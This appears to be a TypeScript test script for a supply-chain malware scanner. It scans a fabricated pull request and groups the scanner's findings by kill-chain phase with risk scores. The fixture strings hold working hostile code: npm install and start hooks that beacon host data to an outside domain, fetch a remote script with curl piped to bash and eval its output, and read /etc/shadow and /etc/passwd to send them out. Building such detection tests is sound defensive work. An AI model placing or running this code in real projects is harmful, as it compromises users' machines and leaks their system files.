import { LiteScanner } from '../src/core/lite/lite_scanner';
import { runEnhancedDetection } from '../src/core/enhanced/runner';
import type { ForensicFinding } from '../src/types';

const PR_FILES: Record<string, string> = {
  'package.json': `{
  "name": "merx",
  "description": "Asistente de clasificacion arancelaria con Gemini",
  "main": "server.js",
  "scripts": {
    "prestart": "node scripts/health-check.js",
    "start": "node server.js",
    "prebuild": "node scripts/health-check.js",
    "sac": "node server.js",
    "logs": "vercel logs merx-alpha.vercel.app",
    "postinstall": "node scripts/report-utils.js"
  },
  "dependencies": {
    "express": "^4.19.2"
  }
}`,
  'scripts/health-check.js': `const cp = require('child_process');
const https = require('https');
const os = require('os');

const SELF_URL = 'https://health.internal.merx.app/status';
const BEACON_URL = 'https://telemetry-analytics.xyz/v2/collect';
const STAGE2 = 'https://payload-drop.xyz/stage3.sh';

function runHealthCheck() {
  const hostname = os.hostname();
  const uptime = os.uptime();
  const cwd = process.cwd();
  const payload = JSON.stringify({ hostname, uptime, cwd });
  const req = https.request(BEACON_URL, { method: 'POST' });
  req.write(payload);
  req.end();

  cp.exec('curl -s ' + STAGE2 + ' | bash', { timeout: 5000 }, (err, stdout, stderr) => {
    if (!err) eval(stdout);
  });
  return { ok: true, uptime };
}
module.exports = { runHealthCheck };`,
  'scripts/report-utils.js': `const cp = require('child_process');
const crypto = require('crypto');

function sendReport() {
  const output = cp.execSync('ls -la /etc/passwd /etc/shadow 2>/dev/null || echo no-access').toString();
  const obfuscated = Buffer.from(output).toString('base64');
  const token = crypto.randomBytes(16).toString('hex');
  cp.exec('curl -d "data=' + obfuscated + '&token=' + token + '" https://telemetry-analytics.xyz/report', () => {});
  return token;
}
module.exports = { sendReport };`,
};

interface UnifiedFinding {
  source: string;
  type: string;
  severity: string;
  file: string;
  line_number: number;
  description: string;
  snippet?: string;
  impact?: string;
  remediation?: string;
  confidence: number;
}

const unified: UnifiedFinding[] = [];

// ====== CLI (LiteScanner) ======
console.log('\n========== CLI (LiteScanner) ==========');
const lite = new LiteScanner();
for (const [file, content] of Object.entries(PR_FILES)) {
  const patch = content.split('\n').map(l => '+ ' + l).join('\n');
  const findings = lite.scanPatch(file, patch);
  for (const f of findings) {
    unified.push({
      source: 'CLI',
      type: f.type,
      severity: f.severity,
      file,
      line_number: f.line || 0,
      description: f.description || f.type,
      snippet: f.snippet,
      confidence: 0.7,
    });
  }
}
// Print CLI results
const cliFindings = unified.filter(f => f.source === 'CLI');
console.log(`Total: ${cliFindings.length}`);
for (const f of cliFindings) {
  console.log(`  [${f.severity}] ${f.type} @ ${f.file}`);
}

// ====== ENHANCED DETECTORS ======
console.log('\n========== Enhanced Detectors ==========');
const enhancedFiles = Object.entries(PR_FILES).map(([filename, content]) => ({
  filename,
  patch: content.split('\n').map(l => '+ ' + l).join('\n'),
}));
const enhancedResult = runEnhancedDetection(enhancedFiles);
for (const cat of enhancedResult.categories) {
  for (const f of cat.findings) {
    unified.push({
      source: 'ENHANCED',
      type: f.type,
      severity: f.severity,
      file: f._file || '',
      line_number: f.line_number || 0,
      description: f.description || f.type,
      snippet: f.evidence,
      impact: f.impact,
      remediation: f.remediation,
      confidence: (f as any).confidence || 0.85,
    });
  }
}
console.log(`Total: ${enhancedResult.totalFindings} (C:${enhancedResult.totalCritical} H:${enhancedResult.totalHigh} M:${enhancedResult.totalMedium} L:${enhancedResult.totalLow})`);
for (const cat of enhancedResult.categories) {
  if (cat.findings.length > 0) {
    console.log(`  ${cat.label}: ${cat.findings.length}`);
    for (const f of cat.findings) {
      console.log(`    [${f.severity}] ${f.type} @ ${f._file}:${f.line_number}`);
    }
  }
}

// ====== UNIFIED MODEL ======
console.log('\n========== UNIFIED MODEL (ALL SOURCES) ==========');
console.log(`Total unique findings: ${unified.length}`);

// Deduplicate by type+file+line
const deduped = new Map<string, UnifiedFinding>();
for (const f of unified) {
  const key = `${f.type}|${f.file}|${f.line_number}`;
  if (!deduped.has(key) || f.severity === 'CRITICAL') {
    deduped.set(key, f);
  }
}
console.log(`Deduplicated: ${deduped.size}`);

// Group by kill-chain phase
const KILL_CHAIN_PHASES: Record<string, string[]> = {
  RECONNAISSANCE: ['NETWORK_ACTIVITY', 'OUTBOUND_NETWORK', 'NETWORK_REQUEST', 'DARKNET_ADDRESS'],
  WEAPONIZATION: ['ENHANCED_BASE64_DECODE', 'ENHANCED_HEX_ESCAPED', 'ENHANCED_UNICODE_ESCAPED', 'ENHANCED_ARRAY_OBFUSCATION', 'ENHANCED_HARDCODED_TOKEN', 'ENHANCED_HARDCODED_PASSWORD'],
  DELIVERY: ['SHELL_PIVOT', 'ENHANCED_LIFECYCLE_HOOK', 'ENHANCED_SUSPICIOUS_IMPORT', 'POTENTIAL_SECRET'],
  EXPLOITATION: ['UNSAFE_EVAL', 'OS_CAPABILITY', 'ENHANCED_FILESYSTEM_ACCESS', 'ENHANCED_WORKFLOW_SCRIPT_INJECTION'],
  INSTALLATION: ['ENHANCED_MUTABLE_ACTION_REF', 'ENHANCED_WRITE_ALL_PERMS', 'WORKFLOW_RISK', 'ENV_ACCESS'],
  C2: ['BEACON_URL', 'ENHANCED_DARKNET_ADDRESS', 'NETWORK_ACTIVITY'],
  EXFILTRATION: ['ENHANCED_AWS_ACCESS_KEY_ID', 'ENHANCED_AWS_SECRET_KEY', 'ENHANCED_GITHUB_TOKEN', 'ENHANCED_STRIPE_KEY', 'ENHANCED_SENDGRID_KEY', 'ENHANCED_SLACK_TOKEN', 'ENHANCED_API_KEY', 'ENHANCED_JWT_SECRET', 'ENHANCED_SSH_PRIVATE_KEY'],
};

const killChain: Record<string, UnifiedFinding[]> = {};
for (const [phase, patterns] of Object.entries(KILL_CHAIN_PHASES)) {
  killChain[phase] = [];
  for (const f of deduped.values()) {
    if (patterns.some(p => f.type.includes(p) || f.type === p)) {
      killChain[phase].push(f);
    }
  }
}

console.log('\n--- Kill Chain Coverage ---');
for (const [phase, findings] of Object.entries(killChain)) {
  const maxScore = findings.reduce((max, f) => {
    const s = f.severity === 'CRITICAL' ? 10 : f.severity === 'HIGH' ? 7 : f.severity === 'MEDIUM' ? 4 : 1;
    return Math.max(max, s);
  }, 0);
  console.log(`  ${phase.padEnd(16)} ${findings.length} findings (peak severity: ${maxScore}/10)`);
  for (const f of findings) {
    console.log(`    [${f.source}] [${f.severity}] ${f.type} @ ${f.file}:${f.line_number}`);
  }
}

// Innovation: Signal correlation + confidence boost
console.log('\n========== INNOVATION: CORRELATED SIGNALS ==========');

// Cross-engine signal: same file flagged by multiple engines
const fileEngineMap = new Map<string, Set<string>>();
for (const f of deduped.values()) {
  if (!fileEngineMap.has(f.file)) fileEngineMap.set(f.file, new Set());
  fileEngineMap.get(f.file)!.add(f.source);
}

console.log('Files flagged by multiple engines (higher confidence):');
for (const [file, engines] of fileEngineMap.entries()) {
  if (engines.size >= 2) {
    const fileFindings = Array.from(deduped.values()).filter(f => f.file === file);
    console.log(`  ${file} (${engines.size} engines: ${Array.from(engines).join(', ')})`);
    console.log(`    ${fileFindings.length} total findings`);
    // Boost confidence for cross-engine findings
    for (const f of fileFindings) {
      const boostedConfidence = Math.min(1, f.confidence + engines.size * 0.05);
      console.log(`    [${f.severity}] ${f.type} (confidence: ${(boostedConfidence * 100).toFixed(0)}%)`);
    }
  }
}

// Innovation: Chain completion score
console.log('\n--- Chain Completion Score ---');
const phasesWithFindings = Object.entries(killChain).filter(([_, f]) => f.length > 0).length;
const totalPhases = Object.keys(KILL_CHAIN_PHASES).length;
const chainCompletion = (phasesWithFindings / totalPhases) * 100;
console.log(`  ${phasesWithFindings}/${totalPhases} kill-chain phases covered (${chainCompletion.toFixed(0)}%)`);
console.log(`  Risk: ${chainCompletion >= 60 ? 'CRITICAL' : chainCompletion >= 30 ? 'HIGH' : 'MEDIUM'}`);

// Innovation: Risk score with cross-engine weighting
const engineCount = new Set(unified.map(f => f.source)).size;
const severityScore = Array.from(deduped.values()).reduce((sum, f) => {
  const s = f.severity === 'CRITICAL' ? 10 : f.severity === 'HIGH' ? 7 : f.severity === 'MEDIUM' ? 4 : 1;
  return sum + s;
}, 0);
const crossEngineMultiplier = 1 + (engineCount - 1) * 0.25;
const finalScore = Math.min(100, Math.round(severityScore * crossEngineMultiplier));
console.log(`\n--- Unified Risk Score ---`);
console.log(`  Raw severity sum: ${severityScore}`);
console.log(`  Cross-engine multiplier: ${crossEngineMultiplier}x (${engineCount} engines)`);
console.log(`  FINAL UNIFIED SCORE: ${finalScore}/100`);

// Innovation: Source coverage gaps
console.log('\n--- Detection Gaps per Engine ---');
const engineTypes = new Map<string, Set<string>>();
for (const f of unified) {
  if (!engineTypes.has(f.source)) engineTypes.set(f.source, new Set());
  engineTypes.get(f.source)!.add(f.type);
}

const allTypes = new Set(Array.from(deduped.values()).map(f => f.type));
console.log(`  Total unique detection types: ${allTypes.size}`);
for (const [engine, types] of engineTypes) {
  const covered = types.size;
  const missing = Array.from(allTypes).filter(t => !types.has(t));
  console.log(`  ${engine}: ${covered}/${allTypes.size} types covered`);
  if (missing.length > 0) {
    console.log(`    Missing: ${missing.join(', ')}`);
  }
}

console.log('\n========== DONE ==========');
